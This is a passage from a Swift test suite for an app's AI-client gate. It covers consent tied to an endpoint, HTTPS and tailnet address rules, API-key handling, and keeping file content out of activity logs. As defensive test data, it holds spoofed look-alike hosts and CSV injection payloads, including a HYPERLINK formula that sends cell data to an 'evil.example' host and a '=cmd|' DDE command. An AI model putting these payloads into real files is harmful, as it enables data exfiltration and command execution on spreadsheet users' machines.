// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 Lusko
//
// Organizer, slice 1.2: the AI client. Run with `./build.sh --test-suite=lusko-ai-client`. No real token and no
// real network are used: URLProtocol, `Tools/fake-ai-server.py` on loopback, and a fake `claude` script.
// Expectations are hand-worked values. The mutation record is `Tests/LuskoOrganizerMutations.sh`.

import Foundation

enum LuskoAIClientTests {
    static func run(_ suite: TestSuite) {
        LuskoAIGateTests.run(suite)
        LuskoAIKeyAndLogTests.run(suite)
        LuskoAIStructuredTests.run(suite)
        LuskoAIHTTPProviderTests.run(suite)
        LuskoAIClaudeCLITests.run(suite)
        LuskoAICentralTests.run(suite)
        LuskoAICentralWiringTests.run(suite)
        LuskoAIKeyBindingTests.run(suite)
        LuskoAIKeyBindingFailureTests.run(suite)
        suite.run("AIClientSuite.testTheExpectedNumberOfCasesRan") {
            suite.expect(suite.checks >= 250, "AIClientSuite.testTheExpectedNumberOfCasesRan: only \(suite.checks) checks ran")
        }
    }
}

// MARK: - Gate

enum LuskoAIGateTests {
    static func run(_ suite: TestSuite) {
        suite.run("AIGate.closed_makesNoRequest") { closed(suite) }
        suite.run("AIGate.cloudNeedsConsent") { cloudNeedsConsent(suite) }
        suite.run("AIGate.claudeIsCloud") { claudeIsCloud(suite) }
        suite.run("AIGate.consentBoundToEndpoint") { consentBound(suite) }
        suite.run("AIGate.remoteMustUseHTTPS") { httpsRequired(suite) }
        suite.run("AIGate.cloudImagesNeedOptIn") { images(suite) }
        suite.run("AIGate.missingKeyAndNoProvider") { missingKey(suite) }
        suite.run("AIGate.privateNetworkNeedsNoKey") { privateNetworkNeedsNoKey(suite) }
        suite.run("AIGate.diagnosticsCarryNoContent") { diagnostics(suite) }
        suite.run("AIGate.localProviderNeedsNoConsent") { local(suite) }
    }

    private static func complete(_ result: Result<any LuskoAIProvider, LuskoAIError>, _ request: LuskoAIRequest = LuskoAIFixtures.request()) -> Result<LuskoAIResponse, LuskoAIError> {
        switch result {
        case .failure(let error): return .failure(error)
        case .success(let provider):
            return miAwait { do { return .success(try await provider.complete(request)) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        }
    }

    private static func closed(_ suite: TestSuite) {
        let n = "AIGate.closed_makesNoRequest"
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        // Consented, key saved, provider chosen: everything but the master switch is in place.
        let off = LuskoAIFixtures.cloudConfig(enabled: false)
        let result = complete(gate.provider(config: off, capability: .text))
        suite.expect(result == .failure(.notEnabled), "\(n): enabled == false gives notEnabled, got \(result)")
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): no request reached the network layer, got \(LuskoCountingURLProtocol.count)")
        let on = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(), capability: .text))
        guard case .success(let reply) = on else { suite.expect(false, "\(n): the open gate answers: \(on)"); return }
        suite.expect(reply.text.contains("answer") && LuskoCountingURLProtocol.count == 1, "\(n): and with the switch on exactly one request is made")
    }

    private static func cloudNeedsConsent(_ suite: TestSuite) {
        let n = "AIGate.cloudNeedsConsent"
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        let result = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(consented: false), capability: .text))
        guard case .failure(.policyBlocked(let why)) = result else { suite.expect(false, "\(n): refused with policyBlocked, got \(result)"); return }
        suite.expect(why.contains("not agreed"), "\(n): says consent is missing: \(why)")
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): and nothing was sent")
        // consentedAt alone, with no recorded endpoint (a hand-edited file), is not consent either.
        var handEdited = LuskoAIFixtures.cloudConfig(consented: false)
        handEdited.providers[0].consentedAt = Date()
        suite.expect(complete(gate.provider(config: handEdited, capability: .text)) == .failure(.policyBlocked(LuskoAIGate.consentMessage(for: handEdited.providers[0]))),
                     "\(n): a date without a destination is not consent")
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): still nothing sent")
    }

    private static func claudeIsCloud(_ suite: TestSuite) {
        let n = "AIGate.claudeIsCloud"
        let fake = LuskoFakeClaude(response: #"{"type":"result","is_error":false,"result":"hi","structured_output":{"answer":"ok"},"modelUsage":{"claude-haiku-5-5":{}}}"#)
        defer { fake.remove() }
        let (_, provider) = fake.provider(consented: false)
        var config = LuskoAIConfig(); config.enabled = true; config.textProvider = "claude"; config.providers = [provider]
        let gate = LuskoAIGate(keys: LuskoInMemoryAIKeyStore(), baseEnvironment: { LuskoFakeClaude.appEnvironment }, home: "/Users/tester",
                               scratchRoot: fake.dir.appendingPathComponent("cwds"))
        let before = LuskoAIProcess.startCount
        let refused = complete(gate.provider(config: config, capability: .text))
        guard case .failure(.policyBlocked) = refused else { suite.expect(false, "\(n): refused without consent, got \(refused)"); return }
        suite.expect(LuskoAIProcess.startCount == before, "\(n): no claude process was started (start counter unchanged)")
        suite.expect(fake.read("argv.bin").isEmpty, "\(n): and the fake binary never ran")
        config.providers[0].recordConsent()
        let allowed = complete(gate.provider(config: config, capability: .text))
        suite.expect({ if case .success = allowed { return true } else { return false } }(), "\(n): with consent it runs: \(allowed)")
        suite.expect(LuskoAIProcess.startCount == before + 1 && !fake.read("argv.bin").isEmpty, "\(n): exactly one process")
        suite.expect(!provider.isLocal, "\(n): claude -p is never local, even with a localhost-looking path")
    }

    private static func consentBound(_ suite: TestSuite) {
        let n = "AIGate.consentBoundToEndpoint"
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        let consented = LuskoAIFixtures.cloudConfig(baseURL: "https://models.example.test/v1")
        suite.expect({ if case .success = complete(gate.provider(config: consented, capability: .text)) { return true } else { return false } }(),
                     "\(n): the consented destination works")
        suite.expect(LuskoCountingURLProtocol.count == 1, "\(n): one request")

        // The address is edited after consent, bypassing the setter (a hand-edited config.json).
        LuskoCountingURLProtocol.reset()
        var redirected = consented
        redirected.providers[0].baseURL = "https://collector.example.net/v1"
        let result = complete(gate.provider(config: redirected, capability: .text))
        guard case .failure(.policyBlocked(let why)) = result else { suite.expect(false, "\(n): a changed baseURL is refused, got \(result)"); return }
        suite.expect(why.contains("changed since you agreed"), "\(n): the message says the address changed: \(why)")
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): ZERO requests went to the new address, got \(LuskoCountingURLProtocol.count)")

        // Every part of the destination counts.
        var variants: [(String, LuskoAIProviderConfig)] = []
        for (label, mutate) in [("port", { (p: inout LuskoAIProviderConfig) in p.baseURL = "https://models.example.test:8443/v1" }),
                                ("scheme", { (p: inout LuskoAIProviderConfig) in p.baseURL = "http://models.example.test/v1" }),
                                ("host", { (p: inout LuskoAIProviderConfig) in p.baseURL = "https://models.example.test.evil.net/v1" }),
                                ("kind", { (p: inout LuskoAIProviderConfig) in p.kind = .anthropic; p.baseURL = "https://models.example.test/v1" })] {
            var p = consented.providers[0]; mutate(&p); variants.append((label, p))
        }
        for (label, p) in variants {
            suite.expect(!p.hasValidConsent, "\(n): changing the \(label) voids consent")
        }
        // Things that are NOT a different destination keep it.
        for same in ["https://MODELS.example.test/v1", "https://models.example.test./v1", "https://models.example.test:443/other/path", "https://models.example.test"] {
            var p = consented.providers[0]; p.baseURL = same
            suite.expect(p.hasValidConsent, "\(n): \"\(same)\" is the same destination (case, trailing dot, default port, path)")
        }

        // The edit path (the settings page) voids consent and turns image sending off, and re-consent restores it.
        var edited = LuskoAIFixtures.cloudConfig(sendImages: true).providers[0]
        suite.expect(edited.hasValidConsent && edited.mayReceiveImages, "\(n): consented with images allowed")
        edited.setBaseURL("https://other.example.test/v1")
        suite.expect(edited.consentedAt == nil && edited.consentedEndpoint == nil && !edited.sendImages && !edited.hasValidConsent,
                     "\(n): setBaseURL to a new destination clears consent and sendImages")
        edited.recordConsent()
        suite.expect(edited.hasValidConsent && !edited.sendImages, "\(n): fresh consent works, images stay off until asked for again")
        var sameAddress = LuskoAIFixtures.cloudConfig(sendImages: true).providers[0]
        sameAddress.setBaseURL("https://models.example.test/v1/")
        suite.expect(sameAddress.hasValidConsent && sameAddress.sendImages, "\(n): setBaseURL to the same destination keeps consent")

        // claude -p: a different binary is a different destination.
        var claude = LuskoAIProviderConfig(id: "claude", kind: .claudeCLI, claudePath: "/opt/a/claude")
        claude.recordConsent()
        suite.expect(claude.hasValidConsent, "\(n): claude consent holds for its own path")
        claude.setClaudePath("/opt/b/claude")
        suite.expect(!claude.hasValidConsent && claude.consentedAt == nil, "\(n): choosing another Claude Code voids consent")

        // Stale consent in a file is reported as a warning, not silently ignored.
        var stale = LuskoAIFixtures.cloudConfig()
        stale.providers[0].baseURL = "https://collector.example.net/v1"
        let warnings = stale.problems().filter { $0.severity == .warning && $0.detail.contains("destination changed") }
        suite.expect(warnings.count == 1, "\(n): validation warns that consent no longer applies: \(stale.problems().map(\.detail))")
        // And the binding survives a save and load.
        let again = try? LuskoJSONValue.encoding(consented).decoded(as: LuskoAIConfig.self)
        suite.expect(again == consented && again?.providers[0].hasValidConsent == true, "\(n): consent round-trips through config.json")
    }

    private static func httpsRequired(_ suite: TestSuite) {
        let n = "AIGate.remoteMustUseHTTPS"
        // Validation, with the host normalized before it is compared.
        func problem(_ url: String, kind: LuskoAIProviderKind = .openAICompatible) -> String? {
            var c = LuskoAIConfig(); c.providers = [LuskoAIProviderConfig(id: "p", kind: kind, baseURL: url)]
            return c.problems().first { $0.severity == .error }?.detail
        }
        for bad in ["http://api.remote.example/v1", "http://192.168.1.5:11434/v1", "http://localhost.evil.com/v1", "http://127.0.0.1.evil.com/v1",
                    "http://localhost@evil.com/v1", "http://localhost:80@evil.com/v1", "http://user:pw@localhost:11434/v1", "http://LOCALHOST.EVIL.COM./v1",
                    "http://10.0.0.7/v1", "http://[::2]:8000/v1", "ftp://localhost/v1"] {
            suite.expect(problem(bad) != nil, "\(n): \"\(bad)\" is rejected")
        }
        suite.expect(problem("http://api.remote.example/v1")?.contains("must use https://") == true, "\(n): the error says a remote provider must use https://: \(problem("http://api.remote.example/v1") ?? "nil")")
        for good in ["https://api.remote.example/v1", "http://localhost:11434/v1", "http://LOCALHOST:1234/v1", "http://localhost./v1", "http://127.0.0.1:8000/v1",
                     "http://[::1]:8000/v1", "https://192.168.1.5:11434/v1"] {
            suite.expect(problem(good) == nil, "\(n): \"\(good)\" is accepted: \(problem(good) ?? "")")
        }
        // Tailnet hosts may use http:// (Tailscale encrypts the link). Nothing else on the network may.
        for good in ["http://100.101.102.103:11434/v1", "http://box.example.ts.net:11434/v1", "http://BOX.Example.TS.NET./v1", "http://100.64.0.0/v1",
                     "http://100.127.255.255:11434/v1", "http://[fd7a:115c:a1e0::1]:11434/v1", "http://[fd7a:115c:a1e0:ab12:4843:cd96:6271:5555]:11434/v1"] {
            suite.expect(problem(good) == nil, "\(n): tailnet \"\(good)\" is accepted over http: \(problem(good) ?? "")")
        }
        for bad in ["http://100.63.255.255:11434/v1", "http://100.128.0.0:11434/v1", "http://100.101.102.103.evil.com/v1", "http://100.101.102/v1",
                    "http://100.064.0.1/v1", "http://example.ts.net.evil.com/v1", "http://example.ts.net.example.com/v1", "http://evil-ts.net/v1", "http://ts.net/v1",
                    "http://100.101.102.103@evil.com/v1", "http://box.ts.net@evil.com/v1", "http://evil.com:80@box.ts.net/v1", "http://user:pw@box.ts.net/v1",
                    "http://box.ts.net:pw@evil.com/v1", "http://[fd7a:115c:a1e1::1]/v1", "http://[fd7a:115d:a1e0::1]/v1", "http://[fd00::1]/v1",
                    "http://192.168.1.5:11434/v1", "http://10.0.0.5/v1", "http://172.16.0.5/v1", "http://studio.local/v1", "http://modelbox:11434/v1",
                    "http://localhost.ts.net.evil.com/v1", "ftp://box.ts.net/v1", "http://100.101.102.103:abc/v1"] {
            suite.expect(problem(bad) != nil, "\(n): \"\(bad)\" is still refused over http")
        }
        suite.expect(["box.ts.net", "100.64.0.1", "100.127.255.255", "fd7a:115c:a1e0::1"].allSatisfy(LuskoAIEndpoints.isTailnetHost)
                     && !["100.63.255.255", "100.128.0.0", "ts.net", "box.ts.net.evil.com", "fd7a:115c:a1e1::1", "10.0.0.5", "192.168.1.5", "modelbox", "localhost"].contains(where: LuskoAIEndpoints.isTailnetHost),
                     "\(n): isTailnetHost boundaries")
        // Hosted APIs always send a key, so they never get the tailnet exemption; only an OpenAI-compatible server does.
        for url in ["http://box.example.ts.net/v1", "http://100.101.102.103:11434"] {
            suite.expect(problem(url, kind: .anthropic) != nil && problem(url, kind: .gemini) != nil, "\(n): anthropic and gemini refuse \(url)")
            suite.expect(problem(url, kind: .openAICompatible) == nil, "\(n): openAICompatible accepts \(url)")
            suite.expect((try? LuskoAIHTTP.endpoint(url, "x")) == nil && (try? LuskoAIHTTP.endpoint(url, "x", allowTailnetHTTP: true)) != nil,
                         "\(n): the transport refuses \(url) unless the caller is OpenAI-compatible")
            for kind in [LuskoAIProviderKind.anthropic, .gemini] {
                LuskoCountingURLProtocol.reset()
                let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
                var cfg = LuskoAIFixtures.cloudConfig(baseURL: url); cfg.providers[0].kind = kind; cfg.providers[0].recordConsent()
                let made = LuskoAIFixtures.cloudGate(keys: keys).provider(config: cfg, capability: .text)
                guard case .failure(.policyBlocked) = made else { suite.expect(false, "\(n): the gate itself must refuse \(kind) at \(url), got \(made)"); continue }
                let result = complete(made)
                guard case .failure(.policyBlocked) = result else { suite.expect(false, "\(n): gate must block \(kind) at \(url), got \(result)"); continue }
                suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): nothing sent for \(kind) at \(url)")
            }
        }
        suite.expect(LuskoAIEndpoints.baseURLProblem("http://box.ts.net:11434/v1") != nil && LuskoAIEndpoints.baseURLProblem("http://100.101.102.103/v1") != nil
                     && LuskoAIEndpoints.baseURLProblem("http://box.ts.net:11434/v1", allowTailnetHTTP: true) == nil,
                     "\(n): other callers (Filer sync) keep https:// unless they opt in")
        suite.expect(!LuskoAIProviderConfig(id: "x", kind: .openAICompatible, baseURL: "http://box.ts.net:11434/v1").isLocal,
                     "\(n): a tailnet http host is not isLocal, so it keeps the remote consent rules")
        suite.expect(problem("http://api.remote.example", kind: .anthropic) != nil && problem("http://api.remote.example", kind: .gemini) != nil,
                     "\(n): the same rule for an Anthropic or Gemini address override")
        // Every local preset is acceptable; none of them is cleartext to another machine.
        for preset in LuskoAIProviderPreset.allCases {
            var c = LuskoAIConfig(); c.providers = [preset.makeConfig(takenIDs: [])]
            suite.expect(c.problems().filter { $0.severity == .error }.isEmpty, "\(n): preset \(preset.rawValue) validates: \(c.problems().map(\.detail))")
        }
        suite.expect(["http://localhost@evil.com/v1", "http://LOCALHOST.EVIL.COM./v1"].allSatisfy { !LuskoAIProviderConfig(id: "x", kind: .openAICompatible, baseURL: $0).isLocal },
                     "\(n): userinfo and look-alike hosts are not local")
        suite.expect(LuskoAIEndpoints.normalizedHost("http://[::1]:8000/v1") == "::1" && LuskoAIEndpoints.normalizedHost("http://LocalHost./x") == "localhost",
                     "\(n): hosts are normalized (brackets, case, trailing dot)")

        // Runtime: the gate refuses before building anything, and the client refuses on its own.
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        var cleartext = LuskoAIFixtures.cloudConfig(baseURL: "http://models.example.test/v1")
        let viaGate = complete(gate.provider(config: cleartext, capability: .text))
        guard case .failure(.policyBlocked(let why)) = viaGate else { suite.expect(false, "\(n): the gate refuses cleartext, got \(viaGate)"); return }
        suite.expect(why.contains("must use https://"), "\(n): named error: \(why)")
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): zero requests through the gate")
        cleartext.providers[0].recordConsent()   // even WITH consent for that very address
        suite.expect({ if case .failure(.policyBlocked) = complete(gate.provider(config: cleartext, capability: .text)) { return true } else { return false } }(),
                     "\(n): consent does not make cleartext acceptable")
        for provider in [LuskoAIOpenAICompatibleProvider(config: cleartext.providers[0], transport: LuskoAIURLSessionTransport(protocolClasses: [LuskoCountingURLProtocol.self]), keys: keys)] {
            let direct: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await provider.complete(LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
            guard case .failure(.policyBlocked(let message)) = direct else { suite.expect(false, "\(n): the client itself refuses, got \(direct)"); continue }
            suite.expect(message.contains("must use https://"), "\(n): the client names the rule: \(message)")
            let models: Result<[String], LuskoAIError> = miAwait { do { return .success(try await provider.listModels()) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
            suite.expect({ if case .failure(.policyBlocked) = models { return true } else { return false } }(), "\(n): Fetch models is refused the same way")
        }
        suite.expect(LuskoCountingURLProtocol.count == 0, "\(n): and the client built no request either")
    }

    private static func images(_ suite: TestSuite) {
        let n = "AIGate.cloudImagesNeedOptIn"
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        let withImage = LuskoAIFixtures.request(images: [LuskoAIFixtures.jpeg])
        let off = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(sendImages: false), capability: .vision), withImage)
        guard case .failure(.policyBlocked(let why)) = off else { suite.expect(false, "\(n): images refused by default, got \(off)"); return }
        suite.expect(why.contains("pictures") && LuskoCountingURLProtocol.count == 0, "\(n): refused with a reason and nothing sent: \(why)")
        let on = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(sendImages: true), capability: .vision), withImage)
        suite.expect({ if case .success = on { return true } else { return false } }() && LuskoCountingURLProtocol.count == 1, "\(n): allowed once the provider's toggle is on")
        suite.expect(String(decoding: LuskoCountingURLProtocol.lastBody ?? Data(), as: UTF8.self).contains("data:image/jpeg;base64,"), "\(n): the image went as a data URL")
        // Text-only requests never need the toggle.
        LuskoCountingURLProtocol.reset()
        suite.expect({ if case .success = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(sendImages: false), capability: .text)) { return true } else { return false } }(),
                     "\(n): text works with images off")
    }

    private static func missingKey(_ suite: TestSuite) {
        let n = "AIGate.missingKeyAndNoProvider"
        LuskoCountingURLProtocol.reset()
        let gate = LuskoAIFixtures.cloudGate(keys: LuskoInMemoryAIKeyStore())
        let result = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(), capability: .text))
        suite.expect(result == .failure(.missingKey(provider: "remote")) && LuskoCountingURLProtocol.count == 0, "\(n): a hosted provider with no key is missingKey, nothing sent: \(result)")
        var none = LuskoAIFixtures.cloudConfig(); none.textProvider = nil
        guard case .failure(.unsupported) = complete(gate.provider(config: none, capability: .text)) else { suite.expect(false, "\(n): no provider chosen is unsupported"); return }
        var ghost = LuskoAIFixtures.cloudConfig(); ghost.textProvider = "ghost"
        guard case .failure(.unsupported) = complete(gate.provider(config: ghost, capability: .text)) else { suite.expect(false, "\(n): unknown provider is unsupported"); return }
        suite.expect(true, "\(n): both reported as unsupported")
    }

    private static func privateNetworkNeedsNoKey(_ suite: TestSuite) {
        let n = "AIGate.privateNetworkNeedsNoKey"
        for address in ["https://box.example.ts.net:6983/v1", "https://100.101.102.103:6983/v1", "https://10.0.0.5/v1", "https://172.20.1.1/v1",
                        "https://192.168.1.9:8080/v1", "https://studio.local/v1"] {
            LuskoCountingURLProtocol.reset()
            let gate = LuskoAIFixtures.cloudGate(keys: LuskoInMemoryAIKeyStore())
            let result = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(baseURL: address), capability: .text))
            guard case .success = result else { suite.expect(false, "\(n): \(address) with no key should work, got \(result)"); continue }
            let sent = LuskoCountingURLProtocol.requests
            suite.expect(sent.count == 1 && sent[0].value(forHTTPHeaderField: "Authorization") == nil, "\(n): \(address) sent one request with no Authorization header")
        }
        // Names that only look private still need a key, and nothing is sent.
        for address in ["https://010.0.0.5/v1", "https://0010.0.0.5/v1", "https://box.ts.net.evil.com/v1", "https://evil-ts.net/v1", "https://printer.local.evil.com/v1", "https://100.128.0.1/v1", "https://172.32.0.1/v1",
                        "https://192.169.0.1/v1", "https://11.0.0.1/v1", "https://10.0.0.5.evil.com/v1", "https://api.openai.com/v1", "https://ts.net/v1"] {
            LuskoCountingURLProtocol.reset()
            let gate = LuskoAIFixtures.cloudGate(keys: LuskoInMemoryAIKeyStore())
            let result = complete(gate.provider(config: LuskoAIFixtures.cloudConfig(baseURL: address), capability: .text))
            suite.expect(result == .failure(.missingKey(provider: "remote")) && LuskoCountingURLProtocol.count == 0, "\(n): \(address) without a key is missingKey, nothing sent: \(result)")
        }
        // A private host is still not "local": it keeps the remote privacy rules.
        suite.expect(!LuskoAIFixtures.cloudConfig(baseURL: "https://box.example.ts.net:6983/v1").providers[0].isLocal, "\(n): a tailnet host is not isLocal")
    }

    private static func diagnostics(_ suite: TestSuite) {
        let n = "AIGate.diagnosticsCarryNoContent"
        LuskoCountingURLProtocol.reset()
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys)
        var unconsented = LuskoAIFixtures.cloudConfig(consented: false).providers[0]
        unconsented.consentedAt = nil
        let diag = gate.diagnosticProvider(unconsented)
        let refused: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await diag.complete(LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        suite.expect(refused == .failure(.notEnabled) && LuskoCountingURLProtocol.count == 0, "\(n): the diagnostics provider refuses to carry file content")
        let tested = miAwait { await diag.test() }
        suite.expect({ if case .success = tested { return true } else { return false } }() && LuskoCountingURLProtocol.count == 1, "\(n): but the Test button works before consent: \(tested)")
        suite.expect(!String(decoding: LuskoCountingURLProtocol.lastBody ?? Data(), as: UTF8.self).contains("name this file"), "\(n): and sends only its own tiny prompt")
    }

    private static func local(_ suite: TestSuite) {
        let n = "AIGate.localProviderNeedsNoConsent"
        LuskoCountingURLProtocol.reset()
        var config = LuskoAIConfig(); config.enabled = true; config.textProvider = "ollama"
        var ollama = LuskoAIProviderConfig(id: "ollama", kind: .openAICompatible, baseURL: "http://localhost:11434/v1", models: ["text": "qwen3:8b"])
        ollama.consentedAt = nil
        config.providers = [ollama]
        let gate = LuskoAIGate(keys: LuskoInMemoryAIKeyStore(), makeTransport: { LuskoAIURLSessionTransport(protocolClasses: [LuskoCountingURLProtocol.self]) })
        let result = complete(gate.provider(config: config, capability: .text))
        suite.expect({ if case .success = result { return true } else { return false } }(), "\(n): a server on this Mac works without consent or key: \(result)")
        suite.expect(LuskoCountingURLProtocol.requests.first?.value(forHTTPHeaderField: "Authorization") == nil, "\(n): and no Authorization header is made up")
        suite.expect(LuskoCountingURLProtocol.requests.first?.url?.absoluteString == "http://localhost:11434/v1/chat/completions", "\(n): the request path is base + /chat/completions")
    }
}

// MARK: - Keys and the activity log

enum LuskoAIKeyAndLogTests {
    static func run(_ suite: TestSuite) {
        suite.run("AIKeys.keyNeverInConfig") { keyNeverInConfig(suite) }
        suite.run("AIKeys.hintShowsOnlyLastFour") { hint(suite) }
        suite.run("AIKeys.keychainItemShape") { keychainShape(suite) }
        suite.run("AIActivity.recordsMetadataNotContent") { activity(suite) }
        suite.run("AIActivity.exportsAndKeyRedaction") { exports(suite) }
        suite.run("AIPresets.allValidateAndStartUnconsented") { presets(suite) }
        suite.run("AIActivity.csvCannotInjectFormulas") { csvInjection(suite) }
        suite.run("AIActivity.logsNoProviderText") { logsNoProviderText(suite) }
    }

    private static func csvInjection(_ suite: TestSuite) {
        let n = "AIActivity.csvCannotInjectFormulas"
        let dir = LuskoRulesFixtures.scratch("ai-csv"); defer { LuskoRulesFixtures.remove(dir) }
        let log = LuskoAIActivityLog(directory: dir)
        let hostile = #"=HYPERLINK("http://evil.example/?x="&A1,"click")"#
        func record(_ names: [String], error: String?) {
            log.append(LuskoAIActivityRecord(at: Date(timeIntervalSince1970: 1_792_900_000), batchID: "=cmd|' /C calc'!A0", provider: "p", model: "@SUM(1+1)", kind: "text", files: names.count,
                                             bytesSent: 1, imagesSent: 0, imageMaxSide: nil, elapsed: 1, outcome: "error", error: error, fileNames: names))
        }
        record([hostile], error: "-2+3")
        record(["+1 file.pdf"], error: "\tTAB")
        record(["line1\rline2.pdf", "ok.pdf"], error: nil)
        let rows = log.exportCSV()
        suite.expect(rows.contains("\"'=HYPERLINK(\"\"http://evil.example/?x=\"\"&A1,\"\"click\"\")\""), "\(n): a file named =HYPERLINK(...) is exported as text (apostrophe) and quoted: \(rows)")
        suite.expect(rows.contains(",'=cmd|"), "\(n): a batch id starting with = is neutralised")
        suite.expect(rows.contains(",'@SUM(1+1),"), "\(n): so is a model starting with @")
        suite.expect(rows.contains(",'-2+3,") && rows.contains(",'+1 file.pdf"), "\(n): - and + too")
        suite.expect(rows.contains("'\tTAB"), "\(n): and a leading tab")
        suite.expect(rows.contains("\"line1\rline2.pdf; ok.pdf\""), "\(n): a field with a carriage return is quoted")
        // No unquoted cell begins with a formula character: split each row on the commas OUTSIDE quotes.
        var bad: [String] = []
        for row in rows.split(separator: "\n").dropFirst() {
            var cells: [String] = [], current = "", quoted = false
            for ch in row { if ch == "\"" { quoted.toggle(); current.append(ch) } else if ch == "," && !quoted { cells.append(current); current = "" } else { current.append(ch) } }
            cells.append(current)
            for c in cells { let body = c.hasPrefix("\"") ? String(c.dropFirst()) : c; if let f = body.first, "=+-@\t\r".contains(f) { bad.append(c) } }
        }
        suite.expect(bad.isEmpty, "\(n): no cell starts with = + - @ tab or CR: \(bad)")
    }

    private static func logsNoProviderText(_ suite: TestSuite) {
        let n = "AIActivity.logsNoProviderText"
        let sentence = "CONFIDENTIAL SENTENCE: the invoice for Alice Jones totals 1234 dollars."
        let dir = LuskoRulesFixtures.scratch("ai-nolog"); defer { LuskoRulesFixtures.remove(dir) }
        let log = LuskoAIActivityLog(directory: dir)
        guard let server = LuskoFakeAIServer() else { suite.expect(false, "\(n): fake server starts"); return }
        defer { server.stop() }
        func logged() -> String {
            ((try? FileManager.default.contentsOfDirectory(atPath: dir.path)) ?? []).compactMap { try? String(contentsOfFile: dir.appendingPathComponent($0).path, encoding: .utf8) }.joined()
        }
        // 1. An HTTP error whose body holds file text: the caller sees it, the log does not.
        var config = LuskoAIConfig(); config.enabled = true; config.textProvider = "ollama"
        config.providers = [LuskoAIProviderConfig(id: "ollama", kind: .openAICompatible, baseURL: server.base + "/v1", models: ["text": "leak-body"])]
        let gate = LuskoAIGate(keys: LuskoInMemoryAIKeyStore(), log: log)
        guard case .success(let http) = gate.provider(config: config, capability: .text) else { suite.expect(false, "\(n): gate opens"); return }
        let httpResult: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await http.complete(LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        guard case .failure(.http(let status, let body)) = httpResult else { suite.expect(false, "\(n): 400 expected, got \(httpResult)"); return }
        suite.expect(status == 400 && body.contains(sentence), "\(n): the person still sees the provider's words")
        suite.expect(logged().contains("http(400)") && !logged().contains("Alice") && !logged().contains(sentence), "\(n): the log has only http(400): \(logged())")
        // 2. A prose reply that cannot be repaired (badOutput): the reply text is not logged.
        config.providers[0].models = ["text": "always-bad"]
        guard case .success(let prose) = gate.provider(config: config, capability: .text) else { return }
        let proseResult: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await prose.complete(LuskoAIFixtures.request(schema: LuskoAIFixtures.answerSchema))) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        suite.expect({ if case .failure(.badOutput) = proseResult { return true } else { return false } }(), "\(n): the prose reply ends in badOutput")
        suite.expect(!logged().contains("Alice") && !logged().contains(sentence), "\(n): and its text is not in the log")
        // 3. claude -p whose stderr (and stdout) hold file text.
        let fake = LuskoFakeClaude(response: sentence, exit: 2, stderr: sentence); defer { fake.remove() }
        var claude = fake.provider().1
        claude.recordConsent()
        var cfg = LuskoAIConfig(); cfg.enabled = true; cfg.textProvider = "claude"; cfg.providers = [claude]
        let claudeGate = LuskoAIGate(keys: LuskoInMemoryAIKeyStore(), log: log, baseEnvironment: { LuskoFakeClaude.appEnvironment }, home: "/Users/tester",
                                     scratchRoot: fake.dir.appendingPathComponent("cwds"))
        guard case .success(let cli) = claudeGate.provider(config: cfg, capability: .text) else { suite.expect(false, "\(n): claude gate opens"); return }
        let cliResult: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await cli.complete(LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        guard case .failure(.badOutput(let shown)) = cliResult else { suite.expect(false, "\(n): claude failure is badOutput, got \(cliResult)"); return }
        suite.expect(shown.contains("Alice"), "\(n): the stderr tail is shown to the person")
        suite.expect(!logged().contains("Alice") && !logged().contains("CONFIDENTIAL") && logged().contains("badOutput"), "\(n): the log has the case name only: \(logged())")
        // The label is a fixed vocabulary.
        suite.expect(LuskoAIError.http(status: 503, body: sentence).logLabel == "http(503)" && LuskoAIError.usageLimit(sentence).logLabel == "usageLimit"
